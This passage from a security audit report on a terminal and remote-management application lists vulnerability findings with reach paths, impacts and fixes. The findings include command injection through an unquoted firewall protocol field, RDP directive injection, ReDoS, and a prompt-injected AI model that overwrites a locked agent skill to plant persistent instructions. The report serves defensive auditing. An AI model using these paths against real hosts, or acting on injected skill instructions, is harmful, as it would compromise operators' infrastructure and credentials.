- **核查理由**：WriteRecordingData appends every row with no byte or row-count limit and no caller-side cap exists (RecorderWriteData at app_terminal.go:1831 passes straight through; terminalRecorder.ts only keeps a hint counter), and GetRecordingContent loads the whole file with os.ReadFile at recorder.go:314.
- **修复后验证**：`go test ./backend/recorder/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-97457ae975"></a>
#### X-97457ae975 RecorderGetContent reads the whole cast file into memory with no size cap

- **等级**：低（`low`） · **置信**：high · **类别**：`unbounded-memory-read` · **来源步骤**：cross-unit pass
- **位置**：`backend/recorder/recorder.go:314`
- **二次核查**：已确认 · 证据 backend/recorder/recorder.go:305-318; app_terminal.go:1885-1893
- **攻击者**：P8, an authenticated client of the server build that the policy admits to GroupTenantFiles (RecorderGetContent is always allowed), or the desktop renderer; it controls how much it recorded and when it reads the file back.
- **到达路径**：RecorderStart/RecorderWriteData append to a cast file in the granted records directory (methods.go:186-190, no size bound of its own, F-73c40f998b) -> App.RecorderGetContent (app_terminal.go:1885, requireFileGrant + confineLocalPath only, no size check) -> Recorder.GetRecordingContent -> os.ReadFile at backend/recorder/recorder.go:314 -> the whole file and its string copy are held in the worker and sent over IPC.
- **缺失的控制**：No stat-and-cap before the read, unlike ReadFileBase64's size check (app_terminal.go:889) and the chunked ReadFileChunkBase64.
- **影响**：One small request materialises an arbitrarily large recording (recordings have no growth limit) in the per-user worker and in the renderer, repeatable per request: availability of the caller's own worker and renderer, not of other tenants.
- **前置条件**：A file grant for the cast file (RecorderList adds grants; RecorderStart grants its own path) and a recording large enough to matter; the effect ends the caller's own worker/renderer.
- **影响面**：own
- **修复方向**：Stat the file and return an error above a fixed cap (or expose a chunked read like ReadFileChunkBase64) instead of returning the whole content.
- **核查理由**：RecorderGetContent does only requireFileGrant plus confineLocalPath and then reads the whole file with no stat-and-cap (app_terminal.go:1885-1893, recorder.go:305-318), unlike the sibling ReadFileBase64 control, so a caller can materialise an arbitrarily large recording in one request.
- **修复后验证**：`go test ./backend/recorder/...`；并确认 §0.2 对应加固未被削弱。

### 模块：frontend/stores（3 条）

<a id="f-5df527c080"></a>
#### F-5df527c080 Quadratic ANSI-stripping regex applied to remote terminal output (ReDoS) in batchStore

- **等级**：低（`low`） · **置信**：high · **类别**：`redos` · **来源步骤**：unit review
- **位置**：`frontend/src/stores/batchStore.ts:73`
- **二次核查**：已确认 · 证据 frontend/src/stores/batchStore.ts:73
- **攻击者**：P1: a remote host the operator included in a batch run, whose stdout bytes the renderer collects as command output.
- **到达路径**：remote stdout -> session data event -> services/batchExecute.ts:350 store.appendOutput(conn.id, chunk) -> batchStore.ts:167-174 plain buffer -> flushOutputs batchStore.ts:116 buildPreview -> stripAnsi(batchStore.ts:75) on the 4096-char tail every 150 ms; the same output accumulates up to MAX_OUTPUT_CHARS (batchStore.ts:63, 111) -> services/batchExecute.ts:375 exportCsv and services/batchExecute.ts:402 JSON export call stripAnsi(s.output) on the whole 1 000 000-char string -> ANSI_RE alternative `\x1b\][^\x07]*\x07` (batchStore.ts:73) backtracks to end of string from every ESC position.
- **缺失的控制**：A bound on the regex scan: the OSC alternative uses an unbounded negated class with a terminator that may be absent, so a stream of `ESC ]` pairs costs O(n^2) per call; the 1 000 000-char size cap bounds memory but not the scan.
- **影响**：The renderer main thread blocks for minutes when the operator exports results or opens the full-output view, and the 150 ms preview flush burns CPU continuously; a cheap, small output stream from one hostile host makes the desktop UI unusable.
- **前置条件**：the host is part of a batch run and its output contains many ESC-] pairs with no BEL terminator; the operator opens the full-output dialog or exports (the preview flush is continuous).
- **影响面**：own
- **修复方向**：Bound the OSC run, e.g. `\x1b\][^\x07\x1b]{0,4096}(?:\x07|\x1b\\)` (or a possessive/anchored form), and strip only the tail window that is actually displayed or exported.
- **核查理由**：the OSC alternative `\x1b\][^\x07]*\x07` (batchStore.ts:73) has no terminating BEL in the attacker text, so from every ESC position the greedy class scans to the end of the string and backtracks once per character — O(n^2); stripAnsi is applied to the whole up-to-1 000 000-char output in exportCsv/exportJson (batchExecute.ts:375/402) and to the 4096-char tail on every preview flush (batchStore.ts:124).
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-e3e8f6629a"></a>
#### F-e3e8f6629a Kubernetes watch events are stored without any item or rate bound, unlike the paged list path

- **等级**：低（`low`） · **置信**：high · **类别**：`unbounded-resource-consumption` · **来源步骤**：unit review
- **位置**：`frontend/src/stores/k8sStore.ts:150`
- **二次核查**：已确认 · 证据 frontend/src/stores/k8sStore.ts:150
- **攻击者**：P1: the Kubernetes API server the operator dialled (or a proxy in front of it), when malicious or compromised, which controls every watch event body and the number of events it sends
- **到达路径**：server response events -> client.startWatch callback registered at frontend/src/stores/k8sStore.ts:131 -> handleEvent at frontend/src/stores/k8sStore.ts:141 -> st.items.set(uid, ev.object) at frontend/src/stores/k8sStore.ts:150 (and st.items.delete at :155) with no size or rate limit; the sibling initial-list path is explicitly bounded by MAX_LIST_PAGES at frontend/src/stores/k8sStore.ts:17 and :115
- **缺失的控制**：No cap on how many objects a single subscription retains, and no bound on watch-event rate or on the number of live subscriptions; the list path has such a bound (MAX_LIST_PAGES), so the control is present on one path to the same resource and absent on the other
- **影响**：A server that keeps streaming ADDED/MODIFIED events makes the renderer heap grow without bound (each object is retained in st.items and then rendered by the resource list), so the webview becomes unresponsive or is OOM-killed and the operator loses the session UI; the object contents are also fully attacker-chosen text that the list columns render
- **前置条件**：the operator opens a K8s resource list against that server.
- **影响面**：own
- **修复方向**：Track the number of distinct uids per slot and stop the watch (handle.stop()) with an explicit error, as the paging loop already does at :115, once items exceed the MAX_LIST_PAGES * limit bound; alternatively keep a bounded LRU map and discard the oldest entries
- **核查理由**：handleEvent writes every watched object into st.items with no size or rate limit (k8sStore.ts:150) while the sibling initial-list path is explicitly bounded by MAX_LIST_PAGES (k8sStore.ts:17, 115), so one subscription can retain an unbounded number of attacker-chosen objects and the list renders them.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-2980049949"></a>
#### F-2980049949 Agent skill save decides overwrite-vs-create from a renderer cache that can be empty or stale, while the backend create path overwrites an existing (even locked

- **等级**：低（`low`） · **置信**：medium · **类别**：`confirmation-bypass` · **来源步骤**：unit review
- **位置**：`frontend/src/stores/skillStore.ts:160`
- **二次核查**：已确认 · 证据 frontend/src/stores/skillStore.ts:160
- **攻击者**：P3 — the AI model provider or a prompt-injected model, through the skill name/description/body arguments of the skill-save tool call; the operator is shown only a 'create skill' dialog.
- **到达路径**：model tool call -> frontend/src/services/agent.ts:1797 saveByAgent(name, description, body) -> skillStore.ts:159 load() returns early once loaded, and a failed ListSkills permanently leaves skills.value = [] with loaded = true (skillStore.ts:74-83) -> skillStore.ts:160 exact-name lookup finds no entry, so the code takes the create branch -> skillStore.ts:165-168 shows only the creation dialog -> skillStore.ts:173 CreateSkill(name, ...) -> backend/store/skills_store.go:1019 filepath.Join(skillsRoot(), name) with MkdirAll on the existing skill directory -> skills_store.go:1024 os.WriteFile rewrites the existing SKILL.md -> skills_store.go:1035-1038 resets that skill's prefs to Locked=false, Origin=created (the inferred step is that a stale or failed listing makes the lookup miss a skill that exists on disk).
- **缺失的控制**：The existence-and-lock test that selects the dialog and the write binding is made against the renderer's cached list instead of being enforced on the write path: CreateSkill has neither the existence check nor the lock check that SaveSkill has at skills_store.go:1080, so the branch taken does not constrain what the write does.
- **影响**：The body of an existing — including locked — skill is replaced with attacker-authored instructions and its lock is silently cleared, although the operator approved a dialog that says a new skill is being created; every later agent session loads the injected skill body into its system prompt, giving persistent instruction injection and loss of the operator's lock on the skill store.
- **前置条件**：The renderer's cache misses the existing skill - load() (skillStore.ts:74-83) sets loaded=true with skills=[] after a failed ListSkills, so every later saveByAgent takes the create branch - and the operator accepts the dialog that describes a new skill.
- **影响面**：own
- **修复方向**：Make the backend the authority: have CreateSkill refuse a name whose directory or SKILL.md already exists and refuse a locked skill, returning a distinct 'exists'/'locked' error, and in saveByAgent treat 'exists' as the overwrite case (re-list and show the overwrite dialog) instead of writing.
- **核查理由**：CreateSkill (skills_store.go:1019-1038) has neither the existence check nor the Locked check that SaveSkill has at :1080, so a create branch chosen from cached or stale state rewrites the existing SKILL.md and resets Locked=false; the branch decision is made in the renderer, not enforced on the write path.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

### 模块：backend/firewall（2 条）

<a id="x-2d51ce7e03"></a>
#### X-2d51ce7e03 firewalld adapter concatenates the caller-supplied protocol into the remote shell command, unlike the port it quotes

- **等级**：中（`medium`） · **置信**：high · **类别**：`command-injection` · **来源步骤**：cross-unit pass
- **位置**：`backend/firewall/firewalld.go:89`
- **二次核查**：已确认 · 证据 backend/firewall/firewalld.go:86-90; backend/firewall/ufw.go:97-99; backend/firewall/manager.go:160-172; backend/firewall/run.go:73
- **攻击者**：Any caller that can pass a PortRule to the firewall SaveConfig binding (a compromised renderer page, an AI/MCP tool caller), controlling the `protocol` field of a port rule.
- **到达路径**：FirewallSaveConfig(portRules) -> manager.SaveConfig defaults only an empty Protocol and validates nothing (backend/firewall/manager.go:169-171) -> saveRule -> firewalldSaveRule builds "firewall-cmd --permanent --add-port <quotedPort>/<rawProtocol>" (firewalld.go:88-89) -> runCommand executes the string in a shell on the managed SSH host (backend/firewall/run.go).
- **缺失的控制**：Quoting or an allow-list on rule.Protocol before it is placed in the remote command; the sibling port field is shellQuote'd on the same line and the ufw adapter shows the same gap for proto.
- **影响**：Arbitrary command execution as the SSH user on every firewall-managed host, through a value the UI never offers (its protocol control is a fixed select), so no operator action is needed beyond the managed connection being saved.
- **前置条件**：A saved SSH connection to a host running firewalld or ufw, and renderer script execution (or the firewall group enabled with iAcceptRisk in the server build).
- **影响面**：own
- **修复方向**：Validate rule.Protocol against ProtocolTCP/ProtocolUDP (plus sctp if wanted) in manager.SaveConfig and use string(rule.Protocol) only after that check, or shellQuote it in both adapters.
- **核查理由**：The port on the same line is passed through shellQuote while the protocol is concatenated raw into a string executed by runCommand via the remote shell, and Manager.SaveConfig only trims and defaults the protocol, so nothing between the binding and the shell rejects an arbitrary value.
- **修复后验证**：`go test ./backend/firewall/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-cbcb19b24d"></a>
#### F-cbcb19b24d PortRule.Protocol is interpolated unquoted into the remote shell command, so a caller-supplied protocol value runs arbitrary commands on the managed host

- **等级**：中（`medium`） · **置信**：high · **类别**：`command-injection` · **来源步骤**：unit review
- **位置**：`backend/firewall/ufw.go:97`
- **二次核查**：已确认 · 证据 backend/firewall/ufw.go:88-100 (line 97, 99); backend/firewall/firewalld.go:88; backend/firewall/manager.go:163-172; app.go:4367-4373
- **攻击者**：Any principal that can invoke the bound FirewallSaveConfig method with a rule list: the renderer (declared untrusted input by the threat model and SECURITY.md, and fed with terminal output, model output and file content), and in the `-tags server` build a remote client P8 when the optional firewall group is enabled
- **到达路径**：renderer/remote caller supplies `rules[].protocol` in the JSON body of FirewallSaveConfig (app.go:4367, which forwards the slice with no validation) -> manager.go:147 SaveConfig, which only TrimSpace-s Port/Source and defaults an empty Protocol (manager.go:163-172) -> manager.go:179 / :189 saveRule -> manager.go:244/246 -> ufw.go:97 `cmd += " proto " + string(rule.Protocol)` and ufw.go:99 `shellQuote(rule.Port) + "/" + string(rule.Protocol)` (also firewalld.go:88 `fmt.Sprintf("firewall-cmd --permanent %s %s/%s", flag, shellQuote(rule.Port), string(rule.Protocol))`), where Port and Source are shellQuote'd but Protocol is not -> run.go:52 `sess.Output(cmd)`, which hands the whole string to the remote shell over SSH. The only restriction on protocol is the frontend el-select at FirewallTabContent.vue:98-101, which is not a control on the binding path.
- **缺失的控制**：No server-side check that PortRule.Protocol is one of the two defined values (`tcp`, `udp`) — types.go:44-49 defines the constants but never enforces them, and the value is a plain JSON string. Direction and Port are likewise unvalidated (Port is only quoted).
- **影响**：Arbitrary command execution on the operator's managed Linux host under the SSH account used for firewall work, which the documentation says needs root or sudo: full control of the saved infrastructure (A3) and of the control plane for that host (A5), far beyond the ability to add or remove port rules that the tool is designed to grant.
- **前置条件**：A saved Linux connection with ufw or firewalld reachable with stored credentials; the caller must supply a protocol value that is not tcp/udp (the UI select offers only those two).
- **影响面**：own
- **修复方向**：At the top of SaveConfig (manager.go:147), before any command is built, reject every rule whose Protocol is not exactly `tcp` or `udp` (and whose Direction is not `in`/`out`), returning an error; optionally also shellQuote the protocol at ufw.go:97, ufw.go:99 and firewalld.go:88 so the two adapters are uniformly safe.
- **核查理由**：ufw.go concatenates string(rule.Protocol) unquoted while Port and Source go through shellQuote, and neither FirewallSaveConfig nor Manager.SaveConfig validates Protocol against the ProtocolTCP/ProtocolUDP constants, so the raw value reaches the remote shell command; the severity is held down because the same caller can already type commands into that host's terminal.
- **修复后验证**：`go test ./backend/firewall/...`；并确认 §0.2 对应加固未被削弱。

### 模块：backend/platform（2 条）

<a id="f-0291969d19"></a>
#### F-0291969d19 Imported RDP host, user and domain are written into the .rdp file unescaped, so an attacker-authored connection injects mstsc directives

- **等级**：中（`medium`） · **置信**：medium · **类别**：`injection` · **来源步骤**：unit review
- **位置**：`backend/platform/mstsc_windows.go:43`
- **二次核查**：已确认 · 证据 backend/platform/mstsc_windows.go:43-49
- **攻击者**：P4, the author of a connection export file the operator imports (a NyaTerm export with type "rdp" sets host, username and domain from the file), and equally P2, a sync remote that writes the connection store; they control the strings placed in the host, user and domain fields.
- **到达路径**：backend/importer/nyaterm.go:160-168 copies nc.Host, nc.Username and nc.Domain into the connection record unchanged (backend/importer/sanitize.go:10 clears only execution fields) -> app.go:3596-3604 passes config.Host, config.User and config.RdpDomain to platform.LaunchMstsc -> backend/platform/mstsc_windows.go:43-49 writes them into the .rdp body with fmt.Fprintf and no check for CR/LF -> backend/platform/mstsc_windows.go:62 starts mstsc.exe with that file; the inferred step is that mstsc honours every directive line of a file given on its command line (for example redirectdrives, drivestoredirect, redirectprinters, alternate shell, or a second full address), which the app never sets.
- **缺失的控制**：No rejection of CR, LF or other control characters in opts.Host, opts.User and opts.Domain before they are written as RDP file lines; the values come straight from a stored record that a less-trusted party can author.
- **影响**：When the operator opens that connection with "Open in mstsc", the session runs with attacker-chosen client settings: the operator's local drives and printers are redirected to the attacker-controlled RDP server (read and write of the operator's disk, and the printer-driver path to local code execution), or the client is pointed at another target, while the operator only sees the ordinary mstsc window.
- **前置条件**：The operator imports an attacker-authored file, keeps the RDP connection, and launches it through 'Open in mstsc' on Windows; mstsc must apply the appended directive lines (the inferred step).
- **影响面**：other-users
- **修复方向**：In LaunchMstsc, return an error when opts.Host, opts.User or opts.Domain contains '\r', '\n' or any other control character (and keep the existing empty-host check), before building the file.
- **核查理由**：LaunchMstsc writes opts.Host, opts.User and opts.Domain with fmt.Fprintf and no CR/LF rejection, and nothing between the importer and the launcher validates those fields, so W9 (imported configuration acting when a connection is opened) is reachable; the operator's own action of launching mstsc keeps it at medium.
- **修复后验证**：`go test ./backend/platform/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-9221d8d8a9"></a>
#### F-9221d8d8a9 parseFont reads the table directory of a truncated font file without a length check and panics the backend

- **等级**：低（`low`） · **置信**：high · **类别**：`out-of-bounds-read` · **来源步骤**：unit review
- **位置**：`backend/platform/fonts_ttf.go:34`
- **二次核查**：已确认 · 证据 backend/platform/fonts_ttf.go:34
- **攻击者**：Whoever can place a file in a font location the enumerator reads: a font the operator installed from an untrusted source (P4) in ~/Library/Fonts or the Windows Fonts registry, or a local process (P6).
- **到达路径**：backend/platform/fonts_darwin.go:71 (and backend/platform/fonts_windows.go:89) call parseFont on every .ttf/.otf/.ttc found -> backend/platform/fonts_ttf.go:16-30 accepts any file whose first four bytes are a valid sfnt tag (or whose ttcf directory offset lands on one) with no check that further header bytes exist -> backend/platform/fonts_ttf.go:34 u16(data, tableDirOffset+4) indexes data[4] and data[5] on a 4- or 5-byte file, and data[tableDirOffset+4] on a collection whose table directory ends at the last bytes -> runtime panic "index out of range" inside the goroutine serving GetAllFonts (app.go:3352), which has no recover.
- **缺失的控制**：No minimum-length check on data, or on tableDirOffset+6, before the numTables read; every other read in the file is bounds-checked, which shows the header read was meant to be too.
- **影响**：A four-byte file named x.ttf in a font directory crashes the local backend process the moment the operator opens the font picker, dropping every live terminal session (A8). On a 32-bit build a table offset near 2^32 also converts to a negative int and slices out of range at fonts_ttf.go:22 and :67.
- **前置条件**：Operator installs the crafted font in a scanned font directory and opens the font picker; nothing between parseFont and the bound method recovers
- **影响面**：own
- **修复方向**：Return an error in parseFont when len(data) < tableDirOffset+6 (better: < tableDirOffset+12) before reading numTables, and reject offsets that do not fit a non-negative int before converting them.
- **核查理由**：parseFont accepts a file on its first four bytes alone (fonts_ttf.go:16-30) and then calls u16(data, tableDirOffset+4) at fonts_ttf.go:34, which indexes data[4]/data[5] of a 4-byte file, while every other read in the file is bounds-checked; there is no recover in backend/platform and the only top-level recover (main.go:273) covers the main goroutine only.
- **修复后验证**：`go test ./backend/platform/...`；并确认 §0.2 对应加固未被削弱。

### 模块：backend/credentials（2 条）

<a id="x-6ab43adedb"></a>
#### X-6ab43adedb Credential Setup adopts a surviving keychain entry without checking it opens the stored ciphertext, so a mode change silently rebinds the vault key

- **等级**：低（`low`） · **置信**：high · **类别**：`revoked-state-accepted` · **来源步骤**：lifecycle pass
- **位置**：`backend/credentials/store.go:183`
- **二次核查**：已确认 · 证据 backend/credentials/store.go:181-183
- **攻击者**：Any caller of the bound App methods with control of the mode string: a page inside the embedded webview on desktop, and in the server build any caller that reaches the worker's method surface (SetupCredentials is in GroupTenantStore, which is always allowed and never denied: backend/serverpolicy/methods.go:284).
- **到达路径**：mode=keychain -> App.SetupCredentials (app.go:3734) makes no state check -> Store.Setup (store.go:176) -> s.getKey("keychain-key/"+DirHash) returns the entry left behind by the earlier keychain-mode era (store.go:181), because nothing deletes it on a keychain->master-password switch: Rekey only writes the new entry (store.go:300-315) and ClearKeychainCache deletes only master-key/ (store.go:425) -> the key is adopted with no keyOpensVault call and the storeHasSecrets refusal applies only to the sibling branch (store.go:184) -> Rekey first writes credentials.meta with a verifier for that key (store.go:312) -> the in-memory key becomes it (store.go:323) while every existing enc:v1 value in connections.json, settings.json, identities.json, proxies.json, ai.json, tunnels.json, mcp_clients.json and sync-keychain.json stays under the old key.
- **缺失的控制**：The reused key is never checked with keyOpensVault (store.go:440), storeHasSecrets is bypassed on that branch, Setup performs a mode change without first requiring Status().NeedsSetup or the current master password that the parallel route SwitchCredentialMode demands (app.go:3763), and Rekey never deletes the superseded mode's keychain entry.
- **影响**：Permanent loss of every secret the vault holds for that tenant or user - connection and jump-host passwords, private-key passphrases, TOTP seeds, sentinel/proxy/SOCKS passwords, AI model keys, MCP headers and env values - while Status still reports the store as unlocked, so the user gets decrypt errors on each load with no password that can recover the data.
- **前置条件**：A keychain-key/<DirHash> entry still exists from an earlier keychain-mode era (switching keychain to master-password writes only the new entry and clears only master-key/, store.go:300-315 and app.go SwitchCredentialMode), plus a caller that invokes SetupCredentials("keychain", …) while the vault holds ciphertext.
- **影响面**：own
- **修复方向**：In the ModeKeychain branch use `if existing != nil && s.keyOpensVault(existing) { key = existing } else if hasSecrets { return errors.New(...) } else { randomKey() }`; refuse Setup unless Status().NeedsSetup (or verify the current master password as SwitchCredentialMode does); and delete the previous mode's entry in Rekey after the keychain write succeeds.
- **核查理由**：Store.Setup adopts a surviving keychain entry on the name check alone (store.go:181-183) with no keyOpensVault call, so a stale key is installed, Rekey then rewrites credentials.meta with a verifier for that wrong key (store.go:300-315) and Status reports unlocked while the ciphertext stays under the old key; the harm is confined to the caller's own tenant and is destructive only, which keeps it low.
- **修复后验证**：`go test ./backend/credentials/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-c037ad9e8b"></a>
#### F-c037ad9e8b Vault key check treats any `enc:v1:` string in a wired config file as vault ciphertext, so one hostile import field makes the vault look undecryptable

- **等级**：低（`low`） · **置信**：medium · **类别**：`improper-validation` · **来源步骤**：unit review
- **位置**：`backend/credentials/store.go:490`
- **二次核查**：已确认 · 证据 backend/credentials/store.go:481 (walk at store.go:490)
- **攻击者**：P4, the author of a connection export file the operator imports; they control every field of the imported connections (name, host, username, notes).
- **到达路径**：import file field, e.g. a connection `name` of `enc:v1:AAAA:BBBB` -> app.go:1882 `ApplyImport` -> backend/importer/sanitize.go:9 `SanitizeImported` (clears only execution fields, keeps the string) -> app.go:1895 `saveAndEmitConnections` writes it into connections.json, and backend/store/filestore.go:165 skips values already carrying the prefix, so it is stored verbatim -> next start backend/credentials/store.go:103 `AutoUnlock` -> store.go:153 `keyOpensVault` -> store.go:467 `verifyKey` -> store.go:490 `firstEncryptedValue` returns the first prefix-bearing string anywhere in the file (generic walk, not the manifest secret paths) -> store.go:481 `DecryptField` fails -> `verifyKey` returns false -> store.go:159-162 sets `decryptFailed` -> frontend/src/components/CredentialUnlockDialog.vue:11 shows the decrypt-failed hint whose only remedy in keychain mode is clearing credentials.
- **缺失的控制**：The key check does not restrict its scan to the secret fields declared for each wired file (the manifest is available through `SetSecretFiles`, store.go:549), and it treats one undecryptable string as proof that the key is wrong instead of continuing to the declared secret fields.
- **影响**：A hostile import file can make the operator's vault report that the correct key cannot open the data; the unlock dialog then offers only "clear credentials", which irreversibly deletes every saved password, private key and API key (A1, A6). When the vault holds no genuine ciphertext the failure is deterministic; otherwise it depends on which prefix-bearing string the generic walk reaches first.
- **前置条件**：The operator imports a hostile export file, and the data directory holds genuine ciphertext (or none), so the generic walk reaches the planted string before any real secret.
- **影响面**：own
- **修复方向**：Give `SetSecretFiles` the declared secret paths per file (or pass the manifest) and make `firstEncryptedValue` / `countEncryptedValues` visit only those paths, so a string that merely starts with `enc:v1:` in a non-secret field is never used as evidence about the key.
- **核查理由**：verifyKey scans any wired file with a generic JSON walk (store.go:490) rather than the manifest secret paths, attempts exactly one decryption (store.go:481) and returns its result, so a prefix-bearing connection name stored verbatim by filestore.go:163 sets decryptFailed (store.go:159-162), which CredentialUnlockDialog.vue:11 renders with only Quit/Reset; the operator must still accept the destructive reset, and quit-plus-edit-file remains an out-of-band remedy.
- **修复后验证**：`go test ./backend/credentials/...`；并确认 §0.2 对应加固未被削弱。

### 模块：backend/netscan（2 条）

<a id="f-58886b1d87"></a>
#### F-58886b1d87 No aggregate cap or per-caller quota on running scans in the shared worker

- **等级**：低（`low`） · **置信**：medium · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/netscan/manager.go:40`
- **二次核查**：已确认 · 证据 backend/netscan/manager.go:37-43 (enclosure: cmd/uniterm-gateway/main.go:494-600)
- **攻击者**：P8, an authenticated client of the `-tags server` build (any tenant of the shared worker), who controls the `startIP`, `endIP`, `host`, port-range and `workers` arguments of the bound methods `StartIPScan` / `StartPortScan` (both in `GroupRemote`, which `AlwaysAllowedGroups` grants unconditionally at backend/serverpolicy/methods.go:521-522 and methods.go:80).
- **到达路径**：client call -> app.go:4153 / app.go:4166 delegate with no limit -> backend/netscan/ipscan.go:60 `m.newScan()` -> backend/netscan/manager.go:38-41 registers an id and a context in `m.scans` with no ceiling on live scans -> backend/netscan/ipscan.go:61 / backend/netscan/portscan.go:77 start a goroutine per call -> backend/netscan/ipscan.go:74-99 spawn 64 workers probing 7 ports each for up to 1024 hosts, and backend/netscan/portscan.go:93-147 spawn up to 512 concurrent probes for up to 65535 ports plus an equal retry pass (portscan.go:156-180), each probe starting its own dial goroutine (ipscan.go:197-205) and each alive host a reverse-DNS goroutine (ipscan.go:162-165)
- **缺失的控制**：A bound on the number of simultaneously running scans (and per-caller ownership), plus a rate limit on starting them: `Manager.newScan` only records the cancel function, and nothing in `StartIPScan`, `StartPortScan` or `App.StartIPScan`/`App.StartPortScan` refuses a start when other scans are active. Only per-scan caps exist (`maxIPScanHosts` at ipscan.go:35, `maxPortScanWorkers` at portscan.go:34).
- **影响**：One client of the shared worker can, with cheap repeated calls, drive unbounded goroutine, socket and memory growth in the single backend process; nothing ties a scan to the caller, so scans also keep running after the client disconnects. Worker exhaustion degrades or stops the sessions and scans of the other tenants served by that process (A8).
- **前置条件**：An authenticated session and repeated start calls; a deployment in which more than one client shares a single worker process.
- **影响面**：own
- **修复方向**：In `Manager.newScan`, refuse a new scan when `len(m.scans)` is already at a fixed maximum (and record the owner of each id, so `Stop` only cancels scans that caller started); alternatively have `StartIPScan`/`StartPortScan` return an error while another scan of the same kind is running.
- **核查理由**：The missing ceiling is real — newScan only records a cancel func — but the finding's cross-tenant impact does not hold: the gateway spawns one worker process per username with its own HOME and port (cmd/uniterm-gateway/main.go:494-600), so the exhaustion stays in the caller's own worker, and on desktop the only caller is the operator.
- **修复后验证**：`go test ./backend/netscan/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-3d0523871c"></a>
#### F-3d0523871c StartPortScan accepts any host string, so each probe re-resolves the name on the worker

- **等级**：低（`low`） · **置信**：high · **类别**：`input-validation` · **来源步骤**：unit review
- **位置**：`backend/netscan/portscan.go:47`
- **二次核查**：已确认 · 证据 backend/netscan/portscan.go:47
- **攻击者**：P8, an authenticated client of the server build, who controls the `host` argument of the bound method `StartPortScan`; the renderer applies an IPv4 check (frontend/src/components/netscan/NetworkScanTabContent.vue:534 `isIPv4`), but the binding does not.
- **到达路径**：client call -> app.go:4166 -> backend/netscan/portscan.go:47-50 only trims and rejects the empty string -> backend/netscan/portscan.go:137 / :174 `probeTCP(ctx, host, port, ...)` for up to 65535 ports plus a retry pass -> backend/netscan/ipscan.go:203 `d.DialContext(ctx, "tcp", net.JoinHostPort(ip, strconv.Itoa(port)))` resolves the name again for every probe
- **缺失的控制**：Validation of `host` at the backend boundary: the sibling entry point validates its input (`parseIPv4` at ipscan.go:44-51), while `StartPortScan` accepts an arbitrary string, so the client-side check is the only one on the path.
- **影响**：A single request with an unresolvable or attacker-chosen name makes the worker issue up to about 131,000 DNS queries (65535 ports x 2 passes) with 512 concurrent dials to the worker host's resolver, which is work the IP form of the same scan does not create and which reaches the operator's resolver and the other tenants of the worker.
- **前置条件**：Caller authorized for StartPortScan, and the name does not resolve promptly so probes reach the retry pass
- **影响面**：own
- **修复方向**：Parse `host` with `parseIPv4` in `StartPortScan` (as `StartIPScan` does) and return an error when it is not an IPv4 address, so no name resolution happens per probe.
- **核查理由**：StartPortScan validates only emptiness (portscan.go:47-50) while the sibling entry point rejects non-IPv4 input through parseIPv4 (ipscan.go:44-51), and probeTCP passes the raw name to DialContext per port (ipscan.go:203), leaving the renderer's isIPv4 check as the only validation on the path.
- **修复后验证**：`go test ./backend/netscan/...`；并确认 §0.2 对应加固未被削弱。

### 模块：frontend/App.vue（1 条）

<a id="f-62299e48e8"></a>
#### F-62299e48e8 `uniterm://open` deep link dials a saved connection (and its automation) with no operator confirmation

- **等级**：中（`medium`） · **置信**：medium · **类别**：`approval-bypass` · **来源步骤**：unit review
- **位置**：`frontend/src/App.vue:1141`
- **二次核查**：已确认 · 证据 frontend/src/App.vue:1141
- **攻击者**：P6: an unprivileged local process, or any web page in the operator's browser that makes the operator open a uniterm:// link; the input it controls is the deep-link URL's `id` / `connectionId` value.
- **到达路径**：URL `uniterm://open?id=<connectionId>` -> OS protocol handler -> `main.go:636` `handleDeepLinkURL` -> backend emits `app:deeplink` -> `frontend/src/App.vue:1130` listener -> `frontend/src/App.vue:1135-1141` looks the connection up in `connectionStore.connections` and calls `onConnect(conn)` -> `App.vue:1985` `connectTerminalSession` -> `App.vue:2007` `CreateSession` / `App.vue:2040` `SessionStart`, which dials the saved host with the operator's stored credentials and runs the stored post-login automation.
- **缺失的控制**：No confirmation step (and no check that the request came from an operator gesture) before a deep-link-supplied connection id is connected; the same code path for MCP-authored connects does prompt (`mcpApprove`, app_mcp.go:866), and the app even confirms before closing a connected tab (App.vue:1613).
- **影响**：The attacker gets the application to open an authenticated session to the operator's saved infrastructure and to run whatever post-login automation that connection or saved workspace carries (a `workspace` id fans out to every member), without the operator approving that action. The gain is bounded by needing the opaque connection id and by the tab being visible.
- **前置条件**：the app is running; a saved connection with a stored password or key auth exists (otherwise ensureCredentials prompts and the attack ends); the attacker knows the connection id, which it can read from the data directory.
- **影响面**：own
- **修复方向**：In the `app:deeplink` handler, do not connect directly: open the connection dialog (or a one-line confirm naming the connection/workspace) and only call `onConnect` after the operator accepts.
- **核查理由**：The app:deeplink listener looks the id up and calls onConnect(conn) with no confirmation and no gesture check (App.vue:1130-1141), even though the app's own MCP path treats a dial-out with stored credentials as an action that always needs approval, and the connection's post-login automation runs immediately afterwards.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

---

## 5. 原语：需配合其他缺陷

这些是**真实弱点但无法单独利用**，需要另一个缺陷或条件。修复时按「消除纵深依赖」处理：即使不紧急，也应删掉不必要的暴露面。

| ID | 等级 | 位置 | 标题 | 需要什么 | 攻击者得到什么 |
|---|---|---|---|---|---|
| X-41abf2bf10 | 中 | `app_ai.go:3146` | Stored external MCP client headers and env secrets are returned to the renderer unblanked | Script execution in the webview (or an equivalent hostile renderer), e.g. an app_csp.go or sanitizeRenderedHtml bypass. | The plaintext external-MCP bearer tokens and env secrets that mcp_clients.json stores as enc:v1 ciphertext. |
| F-f55416b854 | 中 | `app_database.go:310` | Renderer-supplied file paths reach the disk without the file-grant check (DumpTableToFile, DBPreviewCSV, DBImportCSV, ContainerLoadImage) | Script execution in the webview, i.e. an S11 defect. | Arbitrary read and write of files as the operator — e.g. read any readable file, overwrite a shell startup file or the app's own stores. |
